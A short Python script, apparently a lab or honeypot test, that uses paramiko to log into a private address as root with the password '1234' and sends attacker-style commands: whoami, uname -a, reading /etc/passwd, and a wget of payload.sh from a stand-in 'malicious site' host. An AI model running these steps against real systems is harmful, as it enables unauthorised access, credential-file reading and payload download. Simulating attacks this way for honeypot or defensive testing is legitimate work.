import paramiko, time

client = paramiko.SSHClient()
client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
client.connect('172.28.0.10', port=2222, username='root', password='1234')

shell = client.invoke_shell()
time.sleep(1)
if shell.recv_ready():
    print(shell.recv(4096).decode('utf-8', errors='ignore').strip())

for cmd in ["whoami", "uname -a", "cat /etc/passwd", "wget http://site-malicioso.com/payload.sh"]:
    print(f"\n> Executando: {cmd}")
    shell.send(cmd + "\n")
    time.sleep(2)
    if shell.recv_ready():
        print(shell.recv(4096).decode('utf-8', errors='ignore').strip())

client.close()
